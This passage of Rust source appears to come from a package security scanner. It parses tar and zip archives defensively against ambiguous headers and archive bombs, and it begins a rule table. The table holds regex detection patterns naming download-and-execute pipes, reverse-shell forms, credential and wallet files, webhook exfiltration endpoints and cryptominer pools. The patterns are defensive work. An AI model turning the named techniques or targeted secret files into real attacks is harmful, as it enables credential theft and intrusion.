                .store(true, std::sync::atomic::Ordering::Relaxed);
            return Ok(0);
        }
        let take = (buf.len() as u64).min(self.left) as usize;
        let n = self.inner.read(&mut buf[..take])?;
        self.left -= n as u64;
        Ok(n)
    }
}

/// Reads every gzip member of a file, and stops without error at bytes that do
/// not start another member, as gzip(1) does after a warning; `trailing` says so.
struct GzMembers {
    /// Between members: the input, positioned after the last member read.
    input: Option<std::io::BufReader<File>>,
    /// Inside a member.
    current: Option<flate2::bufread::GzDecoder<std::io::BufReader<File>>>,
    trailing: std::sync::Arc<std::sync::atomic::AtomicBool>,
}

impl Read for GzMembers {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        use std::io::BufRead as _;
        if buf.is_empty() {
            return Ok(0);
        }
        loop {
            if let Some(decoder) = self.current.as_mut() {
                let n = decoder.read(buf)?;
                if n > 0 {
                    return Ok(n);
                }
                // The member ended: take the input back for the next one.
                self.input = self
                    .current
                    .take()
                    .map(flate2::bufread::GzDecoder::into_inner);
            }
            let Some(mut input) = self.input.take() else {
                return Ok(0);
            };
            // Zero padding between members is skipped, as Python's gzip does. A
            // buffer can hold a single byte, so only the first byte decides.
            let first = loop {
                let head = input.fill_buf()?;
                let Some(&b) = head.first() else {
                    return Ok(0);
                };
                if b != 0 {
                    break b;
                }
                let zeros = head.iter().take_while(|&&z| z == 0).count();
                input.consume(zeros);
            };
            if first != 0x1f {
                self.trailing
                    .store(true, std::sync::atomic::Ordering::Relaxed);
                return Ok(0);
            }
            self.current = Some(flate2::bufread::GzDecoder::new(input));
        }
    }
}

type BudgetedTar = (
    Box<dyn Read + Send>,
    std::sync::Arc<std::sync::atomic::AtomicBool>,
    std::sync::Arc<std::sync::atomic::AtomicBool>,
);

fn tar_reader_budget(path: &Path, container: ContainerKind, budget: u64) -> Result<BudgetedTar> {
    let file = File::open(path).with_context(|| format!("Cannot open {}", path.display()))?;
    let trailing = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let reader: Box<dyn Read + Send> = if container == ContainerKind::TarGz {
        // npm and pip read every gzip member (`cat a.tgz b.tgz`), not only the first.
        Box::new(GzMembers {
            input: Some(std::io::BufReader::new(file)),
            current: None,
            trailing: trailing.clone(),
        })
    } else {
        Box::new(file)
    };
    let exhausted = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let reader: Box<dyn Read + Send> = Box::new(BudgetReader {
        inner: reader,
        left: budget,
        exhausted: exhausted.clone(),
    });
    Ok((reader, exhausted, trailing))
}

/// What a tar walk sees of one logical entry (extension headers are folded in).
pub(crate) struct TarItem<'a> {
    /// 0-based index among the logical entries.
    pub(crate) ordinal: usize,
    /// Resolved path: PAX `path`, GNU long name, or the header's own.
    pub(crate) path: String,
    pub(crate) kind: tar::EntryType,
    pub(crate) size: u64,
    pub(crate) mode: Option<u32>,
    /// Where a symbolic or hard link points.
    pub(crate) link: Option<String>,
    /// The entry follows the end-of-archive marker. npm, pip, dpkg, cargo and
    /// GNU tar never extract it.
    pub(crate) after_end: bool,
    pub(crate) reader: &'a mut dyn Read,
}

/// How one tar walk ended.
#[derive(Debug, Default)]
pub(crate) struct TarWalk {
    /// PAX header entries seen.
    pub(crate) pax_headers: usize,
    /// The walk stopped at a budget.
    pub(crate) cut: bool,
    /// The gzip stream ended in bytes that are not a gzip member.
    trailing: bool,
    /// The stream ended without the two zero blocks that close a tar.
    unterminated: bool,
    /// A long-name or PAX header at the end describes no entry.
    dangling: bool,
    /// Entries follow a zero block, where tar readers disagree.
    resumed: bool,
}

/// How the notes about a damaged or ambiguous end of a tar start.
const TAR_GAP: &str = "the tar stream";

impl TarWalk {
    /// Why the walk cannot vouch that it saw what every tar reader extracts.
    pub(crate) fn gaps(&self) -> Vec<String> {
        let mut gaps = Vec::new();
        if self.trailing {
            gaps.push("the file has bytes after its last gzip member that are not gzip data; they were ignored, as gzip does".to_string());
        }
        if self.cut {
            return gaps;
        }
        for (hit, text) in [
            (
                self.dangling,
                "ends in a long-name or PAX header without its entry; it may have been cut",
            ),
            (
                self.unterminated,
                "has no end-of-archive marker; it may have been cut",
            ),
            (
                self.resumed,
                "has entries after a zero block, where some tar readers stop; they are listed",
            ),
        ] {
            if hit {
                gaps.push(format!("{TAR_GAP} {text}"));
            }
        }
        gaps
    }
}

/// Counts what the tar library reads, to find the zero blocks it skips.
struct CountingReader<R> {
    inner: R,
    count: std::rc::Rc<std::cell::Cell<u64>>,
}

impl<R: Read> Read for CountingReader<R> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        let n = self.inner.read(buf)?;
        self.count.set(self.count.get() + n as u64);
        Ok(n)
    }
}

#[derive(Default)]
struct PaxRecords {
    path: Option<Vec<u8>>,
    link: Option<Vec<u8>>,
    size: Option<u64>,
}

/// Why the records of a PAX header are refused.
enum PaxFault {
    /// Not `len key=value\n` records, or a size that is not decimal digits.
    Malformed,
    /// Records of a sparse file. The entry's stored name and data are not the
    /// ones GNU tar, dpkg-deb and Python extract.
    Sparse,
    /// An empty `path`, `linkpath` or `size`, or a NUL in a name. Some readers
    /// fall back to the header's field, others use the value.
    Ambiguous,
}

impl PaxFault {
    const fn message(&self) -> &'static str {
        match self {
            Self::Malformed => "The tar archive has a PAX header that is not made of well-formed records; other tar readers parse it differently, so it was refused.",
            Self::Sparse => "The tar archive stores a sparse file; other tar readers extract it under a different name or with different content, so it was refused.",
            Self::Ambiguous => "The tar archive has a PAX header with an empty path, link target or size, or a name that contains NUL; other tar readers resolve it differently, so it was refused.",
        }
    }
}

impl From<()> for PaxFault {
    fn from((): ()) -> Self {
        Self::Malformed
    }
}

fn pax_size(value: &[u8]) -> Result<u64, ()> {
    if value.is_empty() || !value.iter().all(u8::is_ascii_digit) {
        return Err(());
    }
    std::str::from_utf8(value)
        .ok()
        .and_then(|v| v.parse().ok())
        .ok_or(())
}

/// The key and value of a PAX record, and the data after it.
type PaxRecord<'a> = (&'a [u8], &'a [u8], &'a [u8]);

/// Split the first `len key=value\n` record off the data of a PAX header.
fn next_pax_record(data: &[u8]) -> Result<PaxRecord<'_>, ()> {
    let space = data.iter().position(|&b| b == b' ').ok_or(())?;
    let len = std::str::from_utf8(&data[..space])
        .ok()
        .filter(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))
        .and_then(|n| n.parse::<usize>().ok())
        .ok_or(())?;
    if len <= space + 1 || len > data.len() {
        return Err(());
    }
    let record = data[space + 1..len].strip_suffix(b"\n").ok_or(())?;
    let equals = record.iter().position(|&b| b == b'=').ok_or(())?;
    Ok((&record[..equals], &record[equals + 1..], &data[len..]))
}

/// Pull the path, link target and size from a PAX extended header. `Err` when
/// the data is not made only of well-formed `len key=value\n` records, or a
/// `size` is not plain decimal digits: other tar readers parse such data
/// differently, so the archive is refused instead of guessed at.
fn pax_records(data: &[u8]) -> Result<PaxRecords, PaxFault> {
    let mut fields = PaxRecords::default();
    let mut rest = data;
    // Zero bytes are padding after the last record.
    while rest.iter().any(|&b| b != 0) {
        let (key, value, next) = next_pax_record(rest)?;
        rest = next;
        if key.starts_with(b"GNU.sparse.") || key == b"SCHILY.realsize" {
            return Err(PaxFault::Sparse);
        }
        if !matches!(key, b"path" | b"linkpath" | b"size") {
            continue;
        }
        if value.is_empty() || value.contains(&0) {
            return Err(PaxFault::Ambiguous);
        }
        match key {
            b"path" => fields.path = Some(value.to_vec()),
            b"linkpath" => fields.link = Some(value.to_vec()),
            _ => fields.size = Some(pax_size(value)?),
        }
    }
    Ok(fields)
}

/// Cut a name at its first NUL, as npm's tar, Python and bsdtar do.
fn cut_at_nul(mut name: Vec<u8>) -> Vec<u8> {
    if let Some(at) = name.iter().position(|&b| b == 0) {
        name.truncate(at);
    }
    name
}

fn gnu_name(data: Vec<u8>) -> Result<Vec<u8>> {
    let name = cut_at_nul(data);
    anyhow::ensure!(
        !name.is_empty(),
        "The tar archive has an empty GNU long name; other tar readers pick different names, so it was refused."
    );
    Ok(name)
}

/// Most bytes of long-name and PAX header data read from one tar. Ordinary
/// archives hold a few KiB; a bomb of 64 KiB headers is decompressed for
/// seconds, so past this the listing stops with a note.
const MAX_TAR_EXTENSION_TOTAL: u64 = 64 * 1024 * 1024;

/// Visit the logical entries of a tar. GNU long-name and PAX headers are read
/// here, with a hard cap, instead of by the tar library (which reads a whole
/// extension entry into memory whatever size the header declares). `visit`
/// returns `false` to stop.
fn walk_tar(
    path: &Path,
    container: ContainerKind,
    visit: &mut dyn FnMut(TarItem<'_>) -> Result<bool>,
) -> Result<TarWalk> {
    walk_tar_budget(path, container, MAX_TAR_STREAM_BYTES, visit)
}

fn walk_tar_budget(
    path: &Path,
    container: ContainerKind,
    budget: u64,
    visit: &mut dyn FnMut(TarItem<'_>) -> Result<bool>,
) -> Result<TarWalk> {
    let (reader, exhausted, trailing) = tar_reader_budget(path, container, budget)?;
    let was_cut = || exhausted.load(std::sync::atomic::Ordering::Relaxed);
    let mut walk = walk_tar_entries(reader, was_cut, visit)?;
    walk.trailing = trailing.load(std::sync::atomic::Ordering::Relaxed);
    Ok(walk)
}

const TAR_BLOCK: u64 = 512;

/// Finds the zero blocks between entries, which the tar library skips.
#[derive(Default)]
struct TarPosition {
    /// Where the next header stands when no zero block precedes it.
    expected: u64,
    /// Zero blocks were followed by an entry.
    resumed: bool,
    /// Two or more of them: the archive had ended.
    after_end: bool,
}

impl TarPosition {
    fn advance<R: Read>(&mut self, entry: &tar::Entry<'_, R>) {
        let zeros = entry.raw_header_position().saturating_sub(self.expected) / TAR_BLOCK;
        self.resumed |= zeros > 0;
        self.after_end |= zeros > 1;
        self.expected = entry
            .raw_file_position()
            .saturating_add(entry.size().div_ceil(TAR_BLOCK).saturating_mul(TAR_BLOCK));
    }
}

const fn is_extension(kind: tar::EntryType) -> bool {
    matches!(
        kind,
        tar::EntryType::GNULongName
            | tar::EntryType::GNULongLink
            | tar::EntryType::XHeader
            | tar::EntryType::XGlobalHeader
    )
}

/// Visit an already bounded stream, including compressed tar members of a Debian
/// package. Sharing this raw walk keeps extension headers under the same limits.
pub(crate) fn walk_tar_entries<R: Read>(
    reader: R,
    was_cut: impl Fn() -> bool,
    visit: &mut dyn FnMut(TarItem<'_>) -> Result<bool>,
) -> Result<TarWalk> {
    let count = std::rc::Rc::new(std::cell::Cell::new(0));
    let mut archive = tar::Archive::new(CountingReader {
        inner: reader,
        count: count.clone(),
    });
    // npm's tar needs two zero blocks to end an archive and Python and bsdtar read
    // on past one; read on to the end of the stream so no entry stays hidden.
    archive.set_ignore_zeros(true);
    let entries = archive
        .entries()
        .map_err(|_| anyhow::anyhow!("The file is not a readable tar archive"))?
        .raw(true);
    let mut walk = TarWalk::default();
    let mut headers = TarHeaders::default();
    let mut position = TarPosition::default();
    let finished = visit_entries(
        entries,
        was_cut,
        &mut headers,
        &mut position,
        &mut walk,
        visit,
    )?;
    walk.pax_headers = headers.pax_headers;
    walk.resumed = position.resumed;
    if finished {
        walk.dangling = headers.pending();
        walk.unterminated =
            !position.after_end && count.get().saturating_sub(position.expected) < 2 * TAR_BLOCK;
    }
    Ok(walk)
}

/// Returns `false` when the caller has what it wanted before the end.
fn visit_entries<R: Read>(
    entries: tar::Entries<'_, R>,
    was_cut: impl Fn() -> bool,
    headers: &mut TarHeaders,
    position: &mut TarPosition,
    walk: &mut TarWalk,
    visit: &mut dyn FnMut(TarItem<'_>) -> Result<bool>,
) -> Result<bool> {
    let mut ordinal = 0usize;
    let mut finished = true;
    for entry in entries {
        let mut entry = match entry {
            Ok(entry) => entry,
            Err(_) if was_cut() => break,
            Err(_) => anyhow::bail!(TAR_DAMAGED),
        };
        let kind = entry.header().entry_type();
        let size = entry.size();
        position.advance(&entry);
        if is_extension(kind) {
            if !headers.read_extension(kind, size, &mut entry)? {
                walk.cut = true;
                break;
            }
            continue;
        }
        check_header(entry.header())?;
        let item = headers.item(ordinal, position.after_end, &mut entry)?;
        ordinal += 1;
        if !visit(item)? {
            finished = false;
            break;
        }
    }
    walk.cut |= was_cut();
    Ok(finished)
}

/// Refuse an entry whose type or name field other tar readers interpret in
/// their own way: they would extract a file this reader names differently.
fn check_header(header: &tar::Header) -> Result<()> {
    let kind = header.entry_type();
    if kind.is_gnu_sparse() {
        anyhow::bail!(PaxFault::Sparse.message());
    }
    if !(kind.is_file()
        || kind.is_dir()
        || kind.is_hard_link()
        || kind.is_symlink()
        || kind.is_character_special()
        || kind.is_block_special()
        || kind.is_fifo())
    {
        anyhow::bail!(
            "The tar archive has an entry of a non-standard type; other tar readers extract it as a file or read it as a header, so it was refused."
        );
    }
    // Python reads the ustar name prefix whatever format the header claims.
    if header.as_ustar().is_none() && header.as_bytes()[345..500].iter().any(|&b| b != 0) {
        anyhow::bail!(
            "The tar archive has a name prefix in a header that is not in ustar format; other tar readers name the file differently, so it was refused."
        );
    }
    Ok(())
}

#[derive(Default)]
struct TarHeaders {
    long_name: Option<Vec<u8>>,
    long_link: Option<Vec<u8>>,
    pax: PaxRecords,
    /// A PAX header was read and its entry has not come yet.
    pax_open: bool,
    pax_headers: usize,
    extensions: usize,
    extension_bytes: u64,
}

impl TarHeaders {
    /// The entry as other tar readers extract it, with the names from the
    /// headers before it.
    fn item<'a, R: Read>(
        &mut self,
        ordinal: usize,
        after_end: bool,
        entry: &'a mut tar::Entry<'_, R>,
    ) -> Result<TarItem<'a>> {
        let kind = entry.header().entry_type();
        let size = entry.size();
        let raw_name = self.resolve_name(kind, size, entry)?;
        let link = self.resolve_link(entry)?;
        Ok(TarItem {
            ordinal,
            path: String::from_utf8_lossy(&raw_name).into_owned(),
            kind,
            size,
            mode: entry.header().mode().ok(),
            link,
            after_end,
            reader: entry,
        })
    }

    /// A header was read whose entry has not come.
    fn pending(&self) -> bool {
        self.long_name.is_some() || self.long_link.is_some() || self.pax_open
    }

    fn read_extension(
        &mut self,
        kind: tar::EntryType,
        size: u64,
        entry: &mut dyn Read,
    ) -> Result<bool> {
        self.extensions += 1;
        if self.extensions > MAX_TAR_EXTENSIONS {
            anyhow::bail!(
                "The tar archive has more than {MAX_TAR_EXTENSIONS} long-name or PAX header entries and was refused."
            );
        }
        if size > MAX_TAR_EXTENSION_BYTES {
            anyhow::bail!(
                "The tar archive has a long-name or PAX header that declares {size} bytes (limit {MAX_TAR_EXTENSION_BYTES}); it was refused instead of being read into memory."
            );
        }
        self.extension_bytes = self.extension_bytes.saturating_add(size);
        if self.extension_bytes > MAX_TAR_EXTENSION_TOTAL {
            return Ok(false);
        }
        let mut data = Vec::new();
        entry
            .take(size)
            .read_to_end(&mut data)
            .map_err(|_| anyhow::anyhow!(TAR_DAMAGED))?;
        match kind {
            tar::EntryType::GNULongName => {
                if self.long_name.is_some() {
                    anyhow::bail!(
                        "The tar archive has two GNU long-name headers in a row; other tar readers pick different names, so it was refused."
                    );
                }
                self.long_name = Some(gnu_name(data)?);
            }
            tar::EntryType::GNULongLink => {
                if self.long_link.is_some() {
                    anyhow::bail!("Two GNU long-link headers in a row were refused.");
                }
                self.long_link = Some(gnu_name(data)?);
            }
            tar::EntryType::XHeader => self.update_pax(&data)?,
            tar::EntryType::XGlobalHeader => self.global_pax(&data)?,
            _ => unreachable!("only extension headers are dispatched"),
        }
        Ok(true)
    }

    fn update_pax(&mut self, data: &[u8]) -> Result<()> {
        self.pax_headers += 1;
        self.pax_open = true;
        // Consecutive PAX headers add up: a later one replaces only the
        // keys it carries, as other tar readers do.
        let declared = pax_records(data).map_err(|fault| anyhow::anyhow!(fault.message()))?;
        if declared.path.is_some() {
            self.pax.path = declared.path.map(cut_at_nul);
        }
        if declared.link.is_some() {
            self.pax.link = declared.link.map(cut_at_nul);
        }
        if declared.size.is_some() {
            self.pax.size = declared.size;
        }
        Ok(())
    }

    fn global_pax(&mut self, data: &[u8]) -> Result<()> {
        self.pax_headers += 1;
        let declared = pax_records(data).map_err(|fault| anyhow::anyhow!(fault.message()))?;
        if declared.link.is_some() {
            anyhow::bail!("A global PAX link target was refused.");
        }
        if declared.path.is_some() {
            anyhow::bail!(
                "The tar archive has a global PAX header that sets a path for every entry; other tar readers name files differently from it, so it was refused."
            );
        }
        if declared.size.is_some() {
            anyhow::bail!(
                "The tar archive has a global PAX header that sets a size for every entry; other tar readers extract different files from it, so it was refused."
            );
        }
        Ok(())
    }

    fn resolve_name<R: Read>(
        &mut self,
        kind: tar::EntryType,
        size: u64,
        entry: &tar::Entry<'_, R>,
    ) -> Result<Vec<u8>> {
        self.pax_open = false;
        // npm, bsdtar and Python give the PAX `size` precedence over the header's.
        // This reader walks the raw headers, so a file whose two sizes differ would
        // be read at the wrong offset and hide the entries behind it.
        if let Some(declared) = self.pax.size.take() {
            if declared != size {
                anyhow::bail!(
                    "The tar archive has an entry whose PAX size ({declared}) differs from its header size ({size}); other tar readers extract different files from it, so it was refused."
                );
            }
        }
        // A PAX path and a GNU long name on one entry: which one wins differs
        // between readers, and no packer writes both.
        if self.pax.path.is_some() && self.long_name.is_some() {
            anyhow::bail!(
                "The tar archive has an entry with both a PAX path and a GNU long name; other tar readers pick different names, so it was refused."
            );
        }
        let raw_name = cut_at_nul(
            self.pax
                .path
                .take()
                .or_else(|| self.long_name.take())
                .unwrap_or_else(|| entry.path_bytes().into_owned()),
        );
        // Directories, links and devices have no data in npm's tar, bsdtar and
        // Python, but this raw reader would skip `size` bytes and so hide the
        // entries inside them. A regular entry whose resolved name ends in a slash
        // is a directory to them and the same.
        if size > 0 && (!kind.is_file() || raw_name.ends_with(b"/")) {
            anyhow::bail!(
                "The tar archive has a directory, link or device entry that declares {size} bytes of data; other tar readers extract different files from it, so it was refused."
            );
        }
        Ok(raw_name)
    }

    fn resolve_link<R: Read>(&mut self, entry: &tar::Entry<'_, R>) -> Result<Option<String>> {
        if self.pax.link.is_some() && self.long_link.is_some() {
            anyhow::bail!("Ambiguous PAX and GNU link targets on one entry were refused.");
        }
        let link = self
            .pax
            .link
            .take()
            .or_else(|| self.long_link.take())
            .or_else(|| entry.link_name_bytes().map(std::borrow::Cow::into_owned))
            .map(|bytes| String::from_utf8_lossy(&bytes).into_owned());
        Ok(link)
    }
}

fn regular_tar_path(
    item: &mut TarItem<'_>,
    all_regular: bool,
    ignored: &mut usize,
) -> Result<Option<String>> {
    if !item.kind.is_file() {
        // Cargo never produces devices or FIFOs. Do not silently
        // certify an archive with unsupported member types.
        if all_regular
            && !(item.kind.is_dir() || item.kind.is_hard_link() || item.kind.is_symlink())
        {
            anyhow::bail!("Unsupported special entry in a Cargo package");
        }
        return Ok(None);
    }
    let normalised = normalise_entry_path(&item.path);
    if !all_regular && is_metadata_entry(&normalised) {
        let head = read_head(item.reader);
        if is_appledouble(&normalised, &head) {
            *ignored += 1;
            return Ok(None);
        }
    }
    Ok(Some(normalised))
}

fn list_tar(
    path: &Path,
    container: ContainerKind,
    unsafe_entries: &mut Vec<UnsafeEntry>,
    unsafe_counts: &mut UnsafeCounts,
    all_regular: bool,
) -> Result<(Listing, Vec<String>)> {
    let mut listed = Vec::new();
    let mut past_end = Vec::new();
    let mut truncated = false;
    let mut ignored = 0usize;
    let mut declared = 0u64;
    let mut visited = 0usize;
    let walk = walk_tar(path, container, &mut |mut item| {
        visited += 1;
        // Skipping a non-regular member still spends the decompression budget.
        declared = declared.saturating_add(item.size);
        if visited > MAX_VISITED_ENTRIES || declared > MAX_DECLARED_BYTES {
            truncated = true;
            return Ok(false);
        }
        // Every unsafe entry is counted; only the first findings are kept.
        let found = classify_unsafe(&item.path, item.kind, item.link.clone());
        record_unsafe(found, unsafe_entries, unsafe_counts);
        let Some(normalised) = regular_tar_path(&mut item, all_regular, &mut ignored)? else {
            return Ok(true);
        };
        if listed.len() + past_end.len() >= MAX_LISTED_ENTRIES {
            truncated = true;
            return Ok(false);
        }
        let raw = unsafe_path_kind(&item.path).map(|_| item.path.clone());
        let rows = if item.after_end {
            &mut past_end
        } else {
            &mut listed
        };
        rows.push(Listed {
            path: normalised,
            size: item.size,
            ordinal: item.ordinal,
            raw,
        });
        Ok(true)
    })?;
    // The last entry of a name wins. One behind the end-of-archive marker is
    // never extracted, so it must not replace one that is: those go first.
    past_end.append(&mut listed);
    Ok((
        (past_end, truncated || walk.cut, ignored + walk.pax_headers),
        walk.gaps(),
    ))
}

fn read_tar_files(
    path: &Path,
    container: ContainerKind,
    want: &HashSet<usize>,
) -> Result<HashMap<usize, Vec<u8>>> {
    let mut out = HashMap::new();
    if want.is_empty() {
        return Ok(out);
    }
    let last = want.iter().copied().max().unwrap_or(0);
    walk_tar(path, container, &mut |item| {
        if item.ordinal > last {
            return Ok(false);
        }
        if !want.contains(&item.ordinal) {
            return Ok(true);
        }
        let mut buf = Vec::new();
        item.reader
            .take(MAX_MANIFEST_BYTES.max(MAX_FILE_BYTES) as u64)
            .read_to_end(&mut buf)
            .map_err(|_| anyhow::anyhow!(TAR_DAMAGED))?;
        out.insert(item.ordinal, buf);
        Ok(true)
    })?;
    Ok(out)
}

/// Open a zip archive, with the messages the zip listing reports.
fn open_zip_for_listing(path: &Path) -> Result<zip::ZipArchive<File>> {
    let file = File::open(path).with_context(|| format!("Cannot open {}", path.display()))?;
    zip::ZipArchive::new(file).context("The file is not a readable zip archive")
}

/// Record an entry name that is an unsafe path, keeping at most
/// `MAX_UNSAFE_ENTRIES` findings.
fn note_unsafe_zip_name(
    raw: &str,
    unsafe_entries: &mut Vec<UnsafeEntry>,
    unsafe_counts: &mut UnsafeCounts,
) {
    let found: Vec<UnsafeEntry> = unsafe_path_kind(raw)
        .map(|kind| UnsafeEntry {
            path: raw.to_string(),
            kind,
            target: None,
        })
        .into_iter()
        .collect();
    record_unsafe(found, unsafe_entries, unsafe_counts);
}

/// What the zip listing has gathered so far.
#[derive(Default)]
struct ZipListing {
    listed: Vec<Listed>,
    truncated: bool,
    ignored: usize,
    declared: u64,
}

impl ZipListing {
    /// Whether an entry of `size` declared bytes still fits in the listing;
    /// when it does not, the listing is marked truncated.
    fn admit(&mut self, size: u64) -> bool {
        if self.listed.len() >= MAX_LISTED_ENTRIES {
            self.truncated = true;
            return false;
        }
        self.declared = self.declared.saturating_add(size);
        if self.declared > MAX_DECLARED_BYTES {
            self.truncated = true;
            return false;
        }
        true
    }
}

fn list_zip(
    path: &Path,
    unsafe_entries: &mut Vec<UnsafeEntry>,
    unsafe_counts: &mut UnsafeCounts,
) -> Result<Listing> {
    let mut zip = open_zip_for_listing(path)?;
    let mut state = ZipListing::default();
    for index in 0..zip.len().min(MAX_VISITED_ENTRIES) {
        let mut entry = zip.by_index(index)?;
        if entry.is_dir() {
            continue;
        }
        let raw = entry.name()?.to_string();
        note_unsafe_zip_name(&raw, unsafe_entries, unsafe_counts);
        let name = normalise_entry_path(&raw);
        if is_metadata_entry(&name) && is_appledouble(&name, &read_head(&mut entry)) {
            state.ignored += 1;
            continue;
        }
        if !state.admit(entry.size()) {
            break;
        }
        state.listed.push(Listed {
            path: name,
            size: entry.size(),
            ordinal: index,
            raw: None,
        });
    }
    if zip.len() > MAX_VISITED_ENTRIES {
        state.truncated = true;
    }
    Ok((state.listed, state.truncated, state.ignored))
}

fn read_zip_files(path: &Path, want: &HashSet<usize>) -> Result<HashMap<usize, Vec<u8>>> {
    let mut out = HashMap::new();
    if want.is_empty() {
        return Ok(out);
    }
    let file = File::open(path).with_context(|| format!("Cannot open {}", path.display()))?;
    let mut zip = zip::ZipArchive::new(file)?;
    for &index in want {
        let Ok(entry) = zip.by_index(index) else {
            continue;
        };
        let mut buf = Vec::new();
        if entry
            .take(MAX_MANIFEST_BYTES.max(MAX_FILE_BYTES) as u64)
            .read_to_end(&mut buf)
            .is_ok()
        {
            out.insert(index, buf);
        }
    }
    Ok(out)
}

/// Pick the manifest closest to the package root: depth 0 or 1, never inside
/// `node_modules`, `tests`, fixtures and the like.
///
/// For a directory, `<root>/name` wins and `<top>/name` is the fallback
/// (`preferred_top` first). For a tarball `npm install` strips the first path
/// component of every entry, so a root-level file is dropped and the last
/// `<top>/name` entry in archive order wins; a depth-0 file is used only when
/// no `<top>/name` exists.
pub fn root_manifest<'a>(
    files: &'a [LoadedFile],
    file_name: &str,
    preferred_top: &str,
    tarball: bool,
) -> Option<&'a LoadedFile> {
    let matches = |f: &&LoadedFile| {
        let parts: Vec<&str> = f.path.split('/').collect();
        parts.last() == Some(&file_name) && parts.len() <= 2
    };
    if tarball {
        if let Some(last) = files
            .iter()
            .rev()
            .filter(matches)
            .find(|f| f.path.contains('/'))
        {
            return Some(last);
        }
        return files.iter().rev().find(|f| f.path == file_name);
    }
    let mut candidates: Vec<&LoadedFile> = files.iter().filter(matches).collect();
    candidates.sort_by_key(|f| {
        let depth = f.path.matches('/').count();
        let preferred = f.path.split('/').next() == Some(preferred_top) && depth == 1;
        (depth, !preferred, f.path.clone())
    });
    // A later duplicate of the same path replaces the earlier one.
    let first = candidates.first()?;
    files.iter().rev().find(|f| f.path == first.path)
}

/// Other manifests of the same name at depth 0 or 1 that were not chosen:
/// a package with several candidates is worth a second look.
pub fn competing_manifests(files: &[LoadedFile], file_name: &str, chosen: &str) -> Vec<String> {
    let mut others: Vec<String> = files
        .iter()
        .filter(|f| {
            let parts: Vec<&str> = f.path.split('/').collect();
            parts.last() == Some(&file_name) && parts.len() <= 2 && f.path != chosen
        })
        .map(|f| f.path.clone())
        .collect();
    others.sort();
    others.dedup();
    others
}

// ---------------------------------------------------------------------------
// Source scanning
// ---------------------------------------------------------------------------

/// Language families the scanner knows.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Lang {
    /// JavaScript and TypeScript.
    Js,
    /// Python.
    Python,
    /// Shell, batch and PowerShell.
    Shell,
}

/// One suspicious construct, with where it is.
#[derive(Debug, Serialize, Deserialize, Clone, PartialEq)]
pub struct SourceFinding {
    /// What was recognised.
    pub rule: String,
    /// Group of rules: download-exec, credential-theft, exfiltration, cryptomining,
    /// backdoor, code-exec, process-exec, obfuscation, persistence, network.
    pub category: String,
    /// Critical, High, Medium or Low.
    pub severity: String,
    /// Path inside the package.
    pub file: String,
    /// 1-based line number.
    pub line: usize,
    /// The matching text with a little context, at most 160 characters.
    pub evidence: String,
    /// Found on a line that looks like a comment or docstring. The severity is
    /// already lowered one step; such a finding never lifts a package to High
    /// on its own (a usage example in documentation is not an attack).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub in_comment: bool,
}

/// What scanning one file produced.
#[derive(Debug, Default, Clone)]
pub struct FileScan {
    /// Findings, at most a few per rule.
    pub findings: Vec<SourceFinding>,
    /// Shannon entropy of the bytes, 0 to 8.
    pub entropy: f32,
    /// 0 to 1.
    pub obfuscation_score: f32,
    /// Python: top-level modules imported.
    pub imports: Vec<String>,
    /// Suspicious URLs found (anonymous file hosts, webhooks, ...).
    pub suspicious_urls: Vec<(String, usize)>,
}

struct Rule {
    name: &'static str,
    category: &'static str,
    severity: &'static str,
    langs: &'static [Lang],
    regex: Regex,
}

const ALL: &[Lang] = &[Lang::Js, Lang::Python, Lang::Shell];
const JS: &[Lang] = &[Lang::Js];
const PY: &[Lang] = &[Lang::Python];

fn rules() -> &'static Vec<Rule> {
    static RULES: OnceLock<Vec<Rule>> = OnceLock::new();
    RULES.get_or_init(|| {
        let table: &[(&str, &str, &str, &[Lang], &str)] = &[
            (
                "Download piped to a shell or interpreter",
                "download-exec",
                "Critical",
                ALL,
                r#"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?((ba|z|da)?sh|python[\d.]*|node|perl|ruby)\b|\b(ba|z|da)?sh\s+-c\s+["']?\$\(\s*(curl|wget)\b|\b(iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b[^\n|]*\|\s*iex\b|\biex\s*\(?[^\n]*DownloadString)"#,
            ),
            (
                "Download, then run",
                "download-exec",
                "High",
                ALL,
                r"(?i)\b(curl|wget)\b[^\n]*(-o|-O|>)\s*\S+[^\n]*(;|&&)\s*(chmod\s+\+x|sh\s|bash\s|\./)",
            ),
            (
                "Private key or cloud credential file",
                "credential-theft",
                "High",
                ALL,
                r"(\.ssh/(id_[a-z0-9_]+|authorized_keys)|\.aws/credentials|/etc/shadow|\.kube/config|wallet\.dat|\.git-credentials|Login Data|Cookies\.sqlite|logins\.json|nkbihfbeogaeaoehlefnkodbefgpgknn)",
            ),
            (
                "Registry or system credential file reference",
                "credential-theft",
                "Medium",
                ALL,
                r"(\.npmrc\b|\.pypirc\b|\.netrc\b|/etc/passwd|\.bash_history|\.docker/config\.json)",
            ),
            (
                "Exfiltration endpoint",
                "exfiltration",
                "High",
                ALL,
                r"(?i)(discord(app)?\.com/api/webhooks|api\.telegram\.org/bot|hooks\.slack\.com/services|(^|[^a-z0-9_$])(webhook\.site|requestbin\.|pipedream\.net|oast\.(pro|live|site|online|fun|me)|interact\.sh|burpcollaborator\.net)\b|\.ngrok(-free)?\.(io|app|dev)\b)",
            ),
            (
                "Anonymous file host",
                "network",
                "Medium",
                ALL,
                r"(?i)(transfer\.sh|pastebin\.com/(raw|api)|anonfiles|temp\.sh|file\.io/)",
            ),
            (
                "Cryptominer indicator",
                "cryptomining",
                "Critical",
                ALL,
                r"(?i)(stratum\+(tcp|ssl|tls)://|\bcryptonight\b|coinhive|coin-hive|crypto-?loot|\bxmrig\b|minexmr|supportxmr|nanopool\.org|moneroocean|hashvault\.pro)",
            ),
            (
                "Reverse shell",
                "backdoor",
                "Critical",
                ALL,
                r"(/dev/tcp/\S+|\bnc(at)?\s+(-\w+\s+)*-e\s|\bbash\s+-i\s*>&|\bmkfifo\b[^\n]*\bnc\b|\bsocat\b[^\n]*exec:|/bin/(ba)?sh\s+-i\b)",
            ),
            (
                "Persistence mechanism",
                "persistence",
                "High",
                ALL,
